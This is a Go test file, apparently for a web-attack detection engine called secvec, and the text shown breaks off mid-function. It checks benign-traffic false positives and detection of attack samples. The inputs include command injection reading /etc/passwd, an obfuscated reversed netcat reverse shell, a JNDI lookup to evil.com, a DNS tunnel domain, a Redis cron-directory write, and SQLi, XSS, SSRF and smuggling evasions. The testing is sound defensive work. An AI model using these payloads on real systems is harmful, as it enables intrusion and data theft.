//go:build secvec_accuracy_wip

package secvec_tests

import (
	"bytes"
	"encoding/json"
	"fmt"
	"github.com/yaklang/secvec"
	"math"
	"reflect"
	"runtime"
	"strings"
	"testing"
	"time"
)

func TestSerialChainContextSuppressionAndWireThreats(t *testing.T) {
	eng, err := secvec.NewDefaultEngine()
	if err != nil {
		t.Fatalf("NewDefaultEngine: %v", err)
	}

	gBefore := runtime.NumGoroutine()

	// 1. Context-aware false-positive suppression: browser ticket reply with SQL & JS keywords
	benignTicketReq := []byte("POST /api/v1/tickets/comment HTTP/1.1\r\n" +
		"Host: support.example.com\r\n" +
		"User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36\r\n" +
		"Accept-Language: en-US,en;q=0.9\r\n" +
		"Sec-Fetch-Mode: cors\r\n" +
		"Content-Type: application/json\r\n\r\n" +
		"{\"ticket_id\":1024,\"note\":\"Please select active records from the union table and update the onload script guide.\"}")
	benignTicketResp := []byte("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\"ok\":true}")

	repBen := eng.AnalyzeHTTP(benignTicketReq, benignTicketResp, secvec.FlowMeta{LatencyMs: 18})
	if len(repBen.ParamHits) != 0 || repBen.TopPayload.IsAttack {
		t.Fatalf("expected 0 false-positive ParamHits on prose JSON comment, got hits=%+v top=%+v",
			repBen.ParamHits, repBen.TopPayload)
	}
	if repBen.TrafficVerdict.Label != secvec.TfcNormalUser {
		t.Errorf("expected TrafficVerdict=TfcNormalUser, got %s", repBen.TrafficVerdict.Label)
	}

	// 2. Real OS Command Injection + Command Echo + Custom Stage
	rawReq := []byte("POST /cgi-bin/netdiag.php?mode=ping HTTP/1.1\r\n" +
		"Host: edge.example.com\r\n" +
		"User-Agent: curl/8.6.0\r\n" +
		"Content-Type: application/x-www-form-urlencoded\r\n\r\n" +
		"target=127.0.0.1%3Bid%3Bcat+%2Fetc%2Fpasswd")
	rawResp := []byte("HTTP/1.1 200 OK\r\n" +
		"Content-Type: text/plain\r\n\r\n" +
		"uid=0(root) gid=0(root) groups=0(root)\n" +
		"root:x:0:0:root:/root:/bin/bash\n" +
		"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")

	rep := eng.AnalyzeHTTP(rawReq, rawResp, secvec.FlowMeta{LatencyMs: 38})
	if len(rep.ParamHits) == 0 || rep.TopPayload.Label != secvec.ClassCMDi {
		t.Fatalf("expected TopPayload=%s, got %s (hits=%+v)", secvec.ClassCMDi, rep.TopPayload.Label, rep.ParamHits)
	}
	if rep.ResponseVerdict.Label != secvec.RespCmdEcho {
		t.Errorf("expected ResponseVerdict=%s, got %s", secvec.RespCmdEcho, rep.ResponseVerdict.Label)
	}
	if rep.TrafficVerdict.Label != secvec.TfcExploitSucceeded {
		t.Errorf("expected TrafficVerdict=%s, got %s", secvec.TfcExploitSucceeded, rep.TrafficVerdict.Label)
	}

	// 3. Stage 3 (256d WireClass): DNS Tunnel, Fragment/Chunk Bypass, Raw Redis Stream, AI-Agent Session
	repDNS := eng.AnalyzeFullStack(nil, nil, secvec.FlowMeta{}, &secvec.WireInput{
		IsUDP:   true,
		DstPort: 53,
		Packets: []secvec.WirePacket{{Dir: secvec.DirClientToServer, PayloadLen: 120, IATMs: 40}},
		DNS: &secvec.DNSInfo{
			QName:       "9f8e7d6c5b4a33221100ffeeddccbbaa998877665544.tunnel.attacker.net",
			QType:       "TXT",
			AnswerBytes: 320,
		},
	})
	if repDNS.WireVerdict.Label != secvec.WireDNSTunnel {
		t.Errorf("expected WireDNSTunnel, got %s (conf=%.2f)", repDNS.WireVerdict.Label, repDNS.WireVerdict.Confidence)
	}

	rawRedis := secvec.WireInputFromRawStream([]byte("*4\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$3\r\ndir\r\n$16\r\n/var/spool/cron/\r\n"), 6379, false)
	repRedis := eng.AnalyzeFullStack(nil, nil, secvec.FlowMeta{}, rawRedis)
	if repRedis.WireVerdict.Label != secvec.WireRawProtoExploit {
		t.Errorf("expected WireRawProtoExploit on raw Redis stream, got %s", repRedis.WireVerdict.Label)
	}

	gAfter := runtime.NumGoroutine()
	if gAfter > gBefore {
		t.Fatalf("single-goroutine serial constraint violated: goroutines grew from %d to %d", gBefore, gAfter)
	}
}

func TestMinifiedJSCodeArticlesAndWAFNDRAttackerAttribution(t *testing.T) {
	eng, err := secvec.NewDefaultEngine()
	if err != nil {
		t.Fatalf("NewDefaultEngine: %v", err)
	}
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}

	// 1. Real minified/bundled JS, _0x obfuscated frontend JS, multi-language code, and security tutorials MUST NOT false-positive
	benignComplexCorpora := []struct {
		name string
		body string
	}{
		{
			"Minified_UMD_Bundle",
			`!function(e,t){"object"==typeof exports&&"undefined"!=typeof module?module.exports=t():"function"==typeof define&&define.amd?define(t):(e="undefined"!=typeof globalThis?globalThis:e||self).PortalTable=t()}(this,(function(){"use strict";function selectRows(e,t){return Array.isArray(e)?e.filter((function(r){return r&&r.status===t})):[]}return{version:"4.1.0",selectRows:selectRows}}));`,
		},
		{
			"Obfuscated_0x_Frontend_JS",
			`var _0x51a2=['querySelector','addEventListener','classList','toggle','selected','preventDefault'];(function(_0x2c11,_0x4f90){var _0x1e88=function(_0x3a01){while(--_0x3a01){_0x2c11['push'](_0x2c11['shift']());}};_0x1e88(++_0x4f90);}(_0x51a2,0x14d));function _0x33b0(_0x10){return _0x51a2[_0x10-0x0];}`,
		},
		{
			"Go_Parameterized_SQL_Source",
			"package store\n\nimport (\n\t\"context\"\n\t\"database/sql\"\n)\n\nfunc QueryOrders(ctx context.Context, db *sql.DB, orgID string) error {\n\trows, err := db.QueryContext(ctx, \"SELECT id, total FROM orders WHERE org_id = $1 ORDER BY created_at DESC\", orgID)\n\tif err != nil {\n\t\treturn err\n\t}\n\tdefer rows.Close()\n\treturn nil\n}",
		},
		{
			"Security_Article_Markdown",
			"# SQL Injection & XSS Mitigation Guide\n\nIn modern web services, always use prepared statements for `SELECT` and `UPDATE` queries instead of string concatenation. For LLM applications, document the `system prompt` parameter clearly in your OpenAPI specification.\n\n- Validate structured input schemas\n- Encode untrusted HTML output",
		},
		{
			"CMS_RichText_Clean_HTML",
			`<article class="kb-post"><h1>Release v2.8 Architecture Notes</h1><p>We upgraded the frontend Webpack bundler so production chunks load 35% faster and database select queries use covering indexes.</p><ul><li>Zero downtime migration</li><li>Updated admin dashboard metrics</li></ul></article>`,
		},
	}

	for _, tc := range benignComplexCorpora {
		p2 := secvec.EmbedPayload2xString(tc.body)
		pred := pm.Predict2x(p2)
		if pred.IsAttack {
			t.Errorf("[%s] false positive on benign code/JS/article: got %s (%s) conf=%.2f",
				tc.name, pred.Label, pred.Meta.CWE, pred.Confidence)
		}
	}

	// 2. Malicious JSFuck / Prototype Pollution / Format String MUST be detected as attacks
	for _, atk := range []struct {
		name string
		raw  string
	}{
		{"JSFuck_Obfusc", "(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+([![]]+[][[]])[+!+[]+[+[]]]"},
		{"Proto_Pollution", `{"__proto__":{"isAdmin":true,"polluted":1}}`},
		{"Format_String", "%08x.%08x.%08x.%08x.%n%n%n"},
	} {
		pred := pm.Predict2x(secvec.EmbedPayload2xString(atk.raw))
		if !pred.IsAttack {
			t.Errorf("[%s] expected IsAttack=true, got %s (conf=%.2f)", atk.name, pred.Label, pred.Confidence)
		}
	}

	// 3. NDR High-QPS Benign SPA Browser (60 RPS, 200 OK, static .min.js assets, browser TLS JA) -> NOT an attacker!
	spaReq := []byte("GET /assets/vendor.91f2a.min.js HTTP/1.1\r\nHost: app.example.com\r\nUser-Agent: Mozilla/5.0 Chrome/131.0.0.0\r\nAccept-Language: en-US\r\n\r\n")
	spaResp := []byte("HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\n\r\n!function(e){\"use strict\";e.ok=!0}(this);")
	repSPA := eng.AnalyzeFullStack(spaReq, spaResp, secvec.FlowMeta{LatencyMs: 8}, &secvec.WireInput{
		DstPort: 443,
		Packets: []secvec.WirePacket{
			{Dir: secvec.DirClientToServer, PayloadLen: 290, TCPFlags: secvec.TCPFlagPSH | secvec.TCPFlagACK, WinSize: 65535, IATMs: 10},
			{Dir: secvec.DirServerToClient, PayloadLen: 1420, TCPFlags: secvec.TCPFlagPSH | secvec.TCPFlagACK, WinSize: 65535, IATMs: 5},
		},
		TLS: &secvec.TLSInfo{Present: true, Version: 0x0304, CipherCount: 16, ExtensionCount: 15, HasGREASE: true, ALPN: "h2", SNI: "app.example.com"},
		Session: &secvec.SessionInfo{
			DurationMs:       1000,
			ReqCount:         60,
			UniquePathCount:  45,
			StaticAssetCount: 40,
			ClaimedBrowserUA: true,
			RequestIATMs:     []float64{14, 16, 15, 18, 13},
		},
	})
	if repSPA.WireVerdict.Label != secvec.WireNormal {
		t.Errorf("expected high-QPS SPA browser WireVerdict=WireNormal, got %s", repSPA.WireVerdict.Label)
	}
	if repSPA.Attacker.IsAttacker {
		t.Errorf("false attacker attribution on high-QPS benign SPA browser: %+v", repSPA.Attacker)
	}

	// 4. WAF + NDR High-Frequency Fuzzer with Spoofed Browser UA + Headless TLS + Error Storm -> Locked as Attacker!
	fuzzReq := []byte("POST /api/v1/orders/detail HTTP/1.1\r\nHost: target.example.com\r\nUser-Agent: Mozilla/5.0 Chrome/131.0.0.0\r\nX-Original-URL: /admin/orders\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nid=1024%27+UNION+SELECT+1,password+FROM+users--")
	fuzzResp := []byte("HTTP/1.1 500 Internal Server Error\r\nContent-Type: application/json\r\n\r\n{\"error\":\"SQLSTATE[42000] syntax error\"}")
	repFuzz := eng.AnalyzeFullStack(fuzzReq, fuzzResp, secvec.FlowMeta{LatencyMs: 19}, &secvec.WireInput{
		DstPort: 443,
		Packets: []secvec.WirePacket{
			{Dir: secvec.DirClientToServer, PayloadLen: 310, TCPFlags: secvec.TCPFlagPSH | secvec.TCPFlagACK, WinSize: 16384, IATMs: 15},
			{Dir: secvec.DirServerToClient, PayloadLen: 165, TCPFlags: secvec.TCPFlagPSH | secvec.TCPFlagACK, WinSize: 16384, IATMs: 7},
		},
		TLS: &secvec.TLSInfo{Present: true, Version: 0x0303, CipherCount: 5, ExtensionCount: 4, HasGREASE: false, ALPN: "http/1.1", SNI: "target.example.com"},
		Session: &secvec.SessionInfo{
			DurationMs:            2000,
			ReqCount:              110,
			UniquePathCount:       2,
			StaticAssetCount:      0,
			Status4xxCount:        65,
			Status5xxCount:        25,
			PostReqCount:          95,
			ParamMutationRate:     0.95,
			DistinctAttackVectors: 3,
			ClaimedBrowserUA:      true,
			RequestIATMs:          []float64{17, 18, 16, 19, 18},
		},
	})
	if repFuzz.WireVerdict.Label != secvec.WireHighFreqFuzzer {
		t.Errorf("expected WireHighFreqFuzzer, got %s (conf=%.2f)", repFuzz.WireVerdict.Label, repFuzz.WireVerdict.Confidence)
	}
	if !repFuzz.Attacker.IsAttacker || !repFuzz.Attacker.HighFrequency || !repFuzz.Attacker.SpoofedClient || !repFuzz.Attacker.ExploitSuccess {
		t.Fatalf("expected full WAF+NDR AttackerProfile lock (highFreq+spoofed+exploitSuccess), got %+v", repFuzz.Attacker)
	}
}

func TestHoldoutBenchmarkQualityGates(t *testing.T) {
	_, pHold := secvec.BuildPayloadBenchmarkDataset()
	pm128, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	rep128 := secvec.Evaluate(pm128, pHold)
	t.Logf("Holdout 128d Payload: Acc=%.2f%% AttackMacroF1=%.4f BenignFPR=%.2f%% HardNegFPR=%.2f%%",
		rep128.OverallAccuracy*100, rep128.AttackMacroF1, rep128.BenignFPR*100, rep128.HardNegFPR*100)
	if rep128.AttackMacroF1 < 0.93 {
		t.Fatalf("Holdout AttackMacroF1 %.4f < 0.93 gate", rep128.AttackMacroF1)
	}
	if rep128.HardNegFPR > 0.01 {
		t.Fatalf("Holdout HardNegFPR %.4f > 1.0%% gate", rep128.HardNegFPR)
	}

	_, reqHold, _, respHold, _, tfcHold := secvec.BuildFlowBenchmarkDataset()
	reqM, _ := secvec.DefaultRequestModel()
	respM, _ := secvec.DefaultResponseModel()
	tfcM, _ := secvec.DefaultTrafficModel()
	if r := secvec.Evaluate(reqM, reqHold); r.AllMacroF1 < 0.94 {
		t.Fatalf("Holdout RequestClass MacroF1 %.4f < 0.94", r.AllMacroF1)
	}
	if r := secvec.Evaluate(respM, respHold); r.AllMacroF1 < 0.94 {
		t.Fatalf("Holdout ResponseClass MacroF1 %.4f < 0.94", r.AllMacroF1)
	}
	if r := secvec.Evaluate(tfcM, tfcHold); r.AllMacroF1 < 0.94 {
		t.Fatalf("Holdout TrafficClass MacroF1 %.4f < 0.94", r.AllMacroF1)
	}

	_, wHold := secvec.BuildWireBenchmarkDataset()
	wireM, _ := secvec.DefaultWireModel()
	if r := secvec.Evaluate(wireM, wHold); r.AllMacroF1 < 0.95 {
		t.Fatalf("Holdout WireClass MacroF1 %.4f < 0.95", r.AllMacroF1)
	}
}

func TestLongDocumentGenreAndNeedleLocalization(t *testing.T) {
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}

	// 1. 30KB production .min.js bundle containing SQL/HTML/localhost string literals -> 0 FP
	jsChunk := `"use strict";function queryRows(e,t){const cfg={url:"http://localhost:3000/api/v1/rows",sql:"SELECT id,name FROM users WHERE active=1",tpl:"<div class=\"row\">ok</div>"};return"function"==typeof e?e(cfg.url,{ok:!0,extra:null}):null}`
	minJS := bytes.Repeat([]byte(jsChunk+";"), 130) // >30KB
	repJS := secvec.AnalyzeDocument(minJS, secvec.SensitivityBalanced)
	if repJS.DominantGenre != "minified_js" {
		t.Fatalf("expected 30KB .min.js DominantGenre=minified_js, got %s", repJS.DominantGenre)
	}
	if secvec.EmbedPayload(minJS) != repJS.AggregatedVec.ToPVec() {
		t.Fatalf("30KB .min.js violated Matryoshka prefix identity")
	}
	if pred := pm.Predict2x(repJS.AggregatedVec); pred.IsAttack {
		t.Fatalf("expected 0 FP on 30KB .min.js bundle, got %s (conf=%.2f)", pred.Label, pred.Confidence)
	}

	// 2. 20KB security blog with ``` fenced PoC blocks -> Balanced 0 FP vs Strict alert
	var blogBuf bytes.Buffer
	blogBuf.WriteString("# Web 安全研究与流量审计指南\n\n")
	para := "在生产网关场景下，分段扫描器需要将代码块围栏内的教学复现示例与正文非围栏区域的真实注入严格区分开来，以兼顾零误报与高检出率。\n\n"
	fence := "```sql\nSELECT username, password FROM admin_users WHERE id = 1 UNION ALL SELECT null, @@version--\n```\n\n"
	for i := 1; blogBuf.Len() < 20500 || i <= 14; i++ {
		blogBuf.WriteString("## 章节段落\n\n")
		blogBuf.WriteString(para)
		if i%3 == 0 {
			blogBuf.WriteString(fence)
		}
	}
	cleanBlog := blogBuf.Bytes()
	repBal := secvec.AnalyzeDocument(cleanBlog, secvec.SensitivityBalanced)
	if pred := pm.Predict2x(repBal.AggregatedVec); pred.IsAttack {
		t.Fatalf("expected 0 FP on fenced security blog under SensitivityBalanced, got %s", pred.Label)
	}
	if repBal.FencedAttackRatio < 0.80 {
		t.Fatalf("expected FencedAttackRatio >= 0.80 on fenced security blog, got %.2f", repBal.FencedAttackRatio)
	}
	repStrict := secvec.AnalyzeDocument(cleanBlog, secvec.SensitivityStrict)
	if pred := pm.Predict2x(repStrict.AggregatedVec); !pred.IsAttack {
		t.Fatalf("expected SensitivityStrict to alert on fenced SQLi PoC, got %s", pred.Label)
	}

	// 3. 20KB document with live unfenced SQLi needle buried past 14KB -> detected & localized!
	var needleDoc bytes.Buffer
	needleDoc.Write(cleanBlog[:14500])
	needleDoc.WriteString("\n\n未过滤外部输入追踪参数：")
	nStart := needleDoc.Len()
	needleDoc.WriteString("id=1' UNION ALL SELECT username,password FROM information_schema.tables-- -")
	nEnd := needleDoc.Len()
	needleDoc.WriteString("\n\n")
	needleDoc.Write(cleanBlog[14500:])

	rawNeedleDoc := needleDoc.Bytes()
	pm64, err := secvec.DefaultPayloadModel64()
	if err != nil {
		t.Fatal(err)
	}
	for _, model := range []*secvec.Model{pm, pm64} {
		r, err := model.DetectPayload(rawNeedleDoc)
		if err != nil || r.Incomplete || r.ScannedBytes != len(rawNeedleDoc) ||
			!r.Alert || r.Review || r.Family != secvec.ClassSQLi ||
			!r.Evidence.Localized || r.Evidence.ByteStart >= nEnd || r.Evidence.ByteEnd <= nStart {
			t.Fatalf("lost localized document evidence: %v %s %+v", err, r.Family, r.Evidence)
		}
		for _, clean := range [][]byte{minJS, cleanBlog} {
			r, err := model.DetectPayload(clean)
			if err != nil || r.Alert || r.Incomplete || r.ScannedBytes != len(clean) {
				t.Fatalf("clean document: %v %s %+v", err, r.Family, r.Evidence)
			}
		}
	}
	spans := secvec.SplitSegments(rawNeedleDoc, 2048)
	if len(spans) < 5 || spans[0].Start != 0 || spans[len(spans)-1].End != len(rawNeedleDoc) {
		t.Fatalf("SplitSegments failed full coverage on %dB doc: got %d spans", len(rawNeedleDoc), len(spans))
	}
	repNeedle := secvec.AnalyzeDocument(rawNeedleDoc, secvec.SensitivityBalanced)
	if secvec.EmbedPayload(rawNeedleDoc) != repNeedle.AggregatedVec.ToPVec() {
		t.Fatalf("20KB needle doc violated Matryoshka prefix identity")
	}
	predNeedle := pm.Predict2x(repNeedle.AggregatedVec)
	if !predNeedle.IsAttack {
		t.Fatalf("failed to detect unfenced needle at byte %d in 20KB doc: got %s", nStart, predNeedle.Label)
	}
	if len(repNeedle.Findings) == 0 {
		t.Fatalf("expected non-empty Findings for localized needle")
	}
	f0 := repNeedle.Findings[0]
	if f0.ByteStart > nEnd+64 || f0.ByteEnd < nStart-64 {
		t.Fatalf("needle localization mismatch: finding=[%d..%d), true=[%d..%d)", f0.ByteStart, f0.ByteEnd, nStart, nEnd)
	}
}

func TestHTTPWorkspaceReuse(t *testing.T) {
	req, resp := benchmarkHTTPFlow()
	ws := &secvec.FlowWorkspace{Meta: secvec.FlowMeta{LatencyMs: 1500}}
	for _, pair := range [][2][]byte{{req, resp}, {nil, resp}, {nil, nil}, {req, nil}} {
		want := secvec.DissectHTTP(pair[0], pair[1], ws.Meta)
		got := secvec.DissectHTTPInto(pair[0], pair[1], ws)
		if !reflect.DeepEqual(want, *got) {
			t.Fatal("reused workspace disagrees with owned dissection")
		}
	}
	saved := secvec.DissectHTTPInto(req, resp, ws)
	clear(req)
	if saved.Host != "api.example.com" {
		t.Fatal("dissection aliases caller's mutable request")
	}
}

func TestHardenedEvasionsSmugglingHTTPQuotasAndBoundedDoS(t *testing.T) {
	eng, err := secvec.NewDefaultEngine()
	if err != nil {
		t.Fatalf("NewDefaultEngine: %v", err)
	}
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}

	// 1. Classic WAF evasions & Stage-2 obfuscated webshell functions
	evasions := []struct {
		name    string
		payload string
	}{
		{"SQLi_VersionComment", "1'/*!50000 UNION*/ SELECT user,password FROM users--"},
		{"SQLi_CaseWhenBlind", "1' OR CASE WHEN 1=1 THEN 1 ELSE 0 END--"},
		{"SQLi_UnquotedUnionProse", "id=1 union select user from password"},
		{"SQLi_SciNotationUnion", "1e1 union select users from password"},
		{"XSS_DialogOnclose", "<dialog open onclose=alert(1)>"},
		{"SSRF_DecimalIP", "http://2852039166/latest/meta-data/"},
		{"CMDi_IFS", ";cat$IFS/etc/passwd"},
		{"CMDi_Getent", ";getent hosts evil.example.com"},
		{"SSI_ExecCmd", `<!--#exec cmd="ls" -->`},
		{"CRLF_ReverseLF", "%0a%0dSet-Cookie: session=evil"},
		{"RCE_8KBPaddingPrintfRev", strings.Repeat("A", 8192) + ";$(printf 'hsab/nib/ e- 4321 1.0.0.721 cn'|rev)"},
		{"JNDI_NestedLower", "${jndi:${lower:l}dap://evil.com/a}"},
		{"WebShell_Hex2bin", `<?php echo hex2bin("6964"); ?>`},
	}
	for _, tc := range evasions {
		pred := pm.Predict2x(secvec.EmbedPayload2xString(tc.payload))
		if !pred.IsAttack {
			t.Errorf("[%s] expected evasion to be detected as attack, got %s (conf=%.2f)", tc.name, pred.Label, pred.Confidence)
		}
	}

	// Stage-3 benign hard-negative regression guards (SQL DDL, W3C traceparent, okhttp Bearer JWT 200 OK)
	cleanDDL := "CREATE TABLE users (\n  id BIGINT PRIMARY KEY,\n  username VARCHAR(64) NOT NULL,\n  created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP\n);"
	if pred := pm.Predict2x(secvec.EmbedPayload2xString(cleanDDL)); pred.IsAttack || pred.AlertCredibility() != 0 || pred.TriageTier() != secvec.TierBenign {
		t.Errorf("unexpected false positive on clean SQL DDL: got %s (conf=%.2f atk=%.2f tier=%s)", pred.Label, pred.Confidence, pred.AttackProb, pred.TriageTier())
	}
	if _, pred := eng.AnalyzePayload([]byte(cleanDDL)); pred.IsAttack {
		t.Errorf("unexpected cascade false positive on clean SQL DDL: got %s (conf=%.2f)", pred.Label, pred.Confidence)
	}
	hiPred := pm.Predict2x(secvec.EmbedPayload2xString("1'/*!50000 UNION*/ SELECT user,password FROM users--"))
	if hiPred.AlertCredibility() < 0.80 || (hiPred.TriageTier() != secvec.TierHigh && hiPred.TriageTier() != secvec.TierCritical) {
		t.Errorf("expected canonical SQLi triage tier High/Critical (>=0.80), got cred=%.2f tier=%s", hiPred.AlertCredibility(), hiPred.TriageTier())
	}
	splitVote := secvec.Prediction{IsAttack: true, Confidence: 0.42, AttackProb: 0.48, ProtoSimilarity: 0.70}
	if got := splitVote.TriageTier(); got != secvec.TierLowNoise || splitVote.AlertCredibility() >= 0.40 {
		t.Errorf("expected split-vote low AttackProb prediction in TierLowNoise (<0.40), got tier=%s cred=%.2f", got, splitVote.AlertCredibility())
	}
	traceParent := "00-7c8de2bab19140949a0c7644ed986f00-bda4b0f37b52f5e7-00"
	if pred := pm.Predict2x(secvec.EmbedPayload2xString(traceParent)); pred.IsAttack {
		t.Errorf("unexpected false positive on W3C traceparent: got %s (conf=%.2f atk=%.2f)", pred.Label, pred.Confidence, pred.AttackProb)
	}
	for _, benignForm := range []string{"17079226R", "paRaDA"} {
		if pred := pm.Predict2x(secvec.EmbedPayload2xString(benignForm)); pred.IsAttack {
			t.Errorf("unexpected false positive on clean alphanumeric form token %q: got %s (conf=%.2f atk=%.2f)", benignForm, pred.Label, pred.Confidence, pred.AttackProb)
		}
	}
	okhttpReq := []byte("GET /api/v2/profile HTTP/1.1\r\nHost: api.example.com\r\nUser-Agent: okhttp/4.12.0\r\nAuthorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyXzEyMyIsImV4cCI6MTk5OTk5OTk5OX0.c2lnbmF0dXJlX2J5dGVzX2hlcmU\r\n\r\n")
	okhttpResp := []byte("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 27\r\n\r\n{\"id\":\"u123\",\"role\":\"user\"}")
	repOkhttp := eng.AnalyzeHTTP(okhttpReq, okhttpResp, secvec.FlowMeta{LatencyMs: 9})
	if repOkhttp.TopPayload.IsAttack || repOkhttp.Attacker.IsAttacker {
		t.Errorf("unexpected false positive on clean okhttp Bearer request: top=%s (%.2f) att=%v role=%s score=%.2f",
			repOkhttp.TopPayload.Label, repOkhttp.TopPayload.Confidence, repOkhttp.Attacker.IsAttacker, repOkhttp.Attacker.Role, repOkhttp.Attacker.Score)
	}

	// 2. .min.js / Markdown inline anti-smuggling vs benign polyfills & file:// markdown links
	jsUnit := `!function(e,t){"use strict";function f(r){return Array.isArray(r)?r.length:0}e.exports=f}(window);` + "\n"
	minJSAttack := strings.Repeat(jsUnit, 28) + `var x="1' UNION ALL SELECT username,password FROM users--";`
	if pred := pm.Predict2x(secvec.EmbedPayload2xString(minJSAttack)); !pred.IsAttack {
		t.Errorf("expected SQLi smuggled inside 2.7KB .min.js to be detected, got %s (conf=%.2f)", pred.Label, pred.Confidence)
	}

	minJSBenignCoreJS := strings.Repeat(jsUnit, 28) + `var poly="<script>document.F=Object<\/script>";`
	if pred := pm.Predict2x(secvec.EmbedPayload2xString(minJSBenignCoreJS)); pred.IsAttack {
		t.Errorf("unexpected false positive on benign .min.js with core-js script literal: got %s (conf=%.2f)", pred.Label, pred.Confidence)
	}

	benignMDWithFileLink := "# Developer Notes\n\nRead [local notes](file:///Users/demo/notes.md) for deployment checklists. Always parameterize `SELECT` statements and document the `system prompt` schema cleanly.\n"
	if pred := pm.Predict2x(secvec.EmbedPayload2xString(benignMDWithFileLink)); pred.IsAttack {
		t.Errorf("unexpected false positive on benign Markdown with local file:// link: got %s (conf=%.2f)", pred.Label, pred.Confidence)
	}

	smuggledInlineDoc := "# API Documentation\n\nThis guide explains safe query formatting in web backends.\n\nBad input sample: `1' UNION ALL SELECT username,password FROM information_schema.tables--`\n\nFollow standard guidelines below.\n"
	repDoc := secvec.AnalyzeDocument([]byte(smuggledInlineDoc), secvec.SensitivityBalanced)
	if pred := pm.Predict2x(repDoc.AggregatedVec); !pred.IsAttack {
		t.Errorf("expected >32B SQLi smuggled inside Markdown inline backticks to be detected, got %s (conf=%.2f)", pred.Label, pred.Confidence)
	}

	// 3. HTTP per-location 48/24/24/48 quotas, JSON-key inspection, and CL+CL smuggling
	var qBuilder strings.Builder
	for i := 0; i < 36; i++ {
		if i > 0 {
			qBuilder.WriteByte('&')
		}
		fmt.Fprintf(&qBuilder, "p%d=val%d", i, i)
	}
	quotaReq := fmt.Sprintf("POST /api/v1/submit?%s HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\n\r\n{\"cmd\":\";cat /etc/passwd\"}", qBuilder.String())
	repQuota := eng.AnalyzeHTTP([]byte(quotaReq), nil, secvec.FlowMeta{LatencyMs: 12})
	if !repQuota.TopPayload.IsAttack || len(repQuota.ParamHits) == 0 {
		t.Errorf("expected POST body CMDi after 36 query params to stay visible (PerLocationQuota), got top=%s hits=%d",
			repQuota.TopPayload.Label, len(repQuota.ParamHits))
	}

	nosqlReq := []byte("POST /api/v1/login HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\n\r\n{\"username\":{\"$ne\":\"\"}}")
	repNoSQL := eng.AnalyzeHTTP(nosqlReq, nil, secvec.FlowMeta{LatencyMs: 8})
	if !repNoSQL.TopPayload.IsAttack || len(repNoSQL.ParamHits) == 0 {
		t.Errorf("expected JSON-key NoSQLi {$ne} to be detected via DissectHTTP, got top=%s hits=%d",
			repNoSQL.TopPayload.Label, len(repNoSQL.ParamHits))
	}

	clSmugReq := []byte("GET /api/v1/items HTTP/1.1\r\nHost: api.example.com\r\nContent-Length: 10\r\nContent-Length: 20\r\n\r\n1234567890")
	vHTTP := secvec.EmbedHTTP2x(clSmugReq, nil, secvec.FlowMeta{})
	repCL := eng.AnalyzeHTTP(clSmugReq, nil, secvec.FlowMeta{})
	if vHTTP[secvec.Dim2xHTTPWAFBypassHdr] < 0.80 || !repCL.Attacker.IsAttacker {
		t.Errorf("expected duplicate Content-Length smuggling to flag Dim2xHTTPWAFBypassHdr (>=0.80) and Attacker, got hdr=%.2f att=%v",
			vHTTP[secvec.Dim2xHTTPWAFBypassHdr], repCL.Attacker.IsAttacker)
	}

	// 4. Bounded DoS latency (<200ms) on 1MB dense complex payload document
	denseUnit := "!function(e){return e||\"1' UNION SELECT 1,2,3-- \"}();\n"
	doc1MB := bytes.Repeat([]byte(denseUnit), (1<<20)/len(denseUnit))
	start := time.Now()
	_ = secvec.AnalyzeDocument(doc1MB, secvec.SensitivityBalanced)
	if elapsed := time.Since(start); elapsed >= 200*time.Millisecond {
		t.Errorf("1MB dense document scan exceeded 200ms DoS budget: took %v", elapsed)
	}
}

func TestTaxonomyChineseCWEAndOnDemandATTACK(t *testing.T) {
	allClasses := append([]string{}, secvec.AllAttackPayloadClasses()...)
	allClasses = append(allClasses, secvec.AllBenignPayloadClasses()...)
	allClasses = append(allClasses,
		secvec.ReqAuthLogin, secvec.ReqAdminControl, secvec.ReqDataQuery, secvec.ReqBulkExport,
		secvec.ReqFileUpload, secvec.ReqDebugMetadata, secvec.ReqWebhookRPC, secvec.ReqStaticAsset,
		secvec.RespNormalAPI, secvec.RespNormalPage, secvec.RespAuthDenied, secvec.RespBizError,
		secvec.RespStackTraceLeak, secvec.RespSecretConfigLeak, secvec.RespDirListing, secvec.RespCmdEcho, secvec.RespAbnormalDump,
		secvec.TfcNormalUser, secvec.TfcNormalAPIClient, secvec.TfcReconScan, secvec.TfcCredentialBrute,
		secvec.TfcExploitBlocked, secvec.TfcExploitSucceeded, secvec.TfcSensitiveLeak, secvec.TfcAIAgentProbe,
		secvec.WireNormal, secvec.WireFragmentBypass, secvec.WireC2Beacon, secvec.WireDNSTunnel,
		secvec.WireSlowDoS, secvec.WireRawProtoExploit, secvec.WireReconSweep, secvec.WireHighFreqFuzzer, secvec.WireAIAgentSession,
	)
	if len(allClasses) != 63 {
		t.Fatalf("expected all 63 builtin classes, got %d", len(allClasses))
	}
	for _, cls := range allClasses {
		m := secvec.LookupClassMeta(cls)
		if m.CNName == "" || m.CNDescription == "" {
			t.Errorf("class %s missing Chinese metadata: CNName=%q CNDescription=%q", cls, m.CNName, m.CNDescription)
		}
		if m.IsAttack {
			if m.CWE == "" || m.AttackID == "" || m.AttackTactic == "" {
				t.Errorf("attack class %s missing CWE/ATT&CK fields: CWE=%q AttackID=%q Tactic=%q", cls, m.CWE, m.AttackID, m.AttackTactic)
			}
			cweName, cweMit := secvec.LookupCWECN(m.CWE)
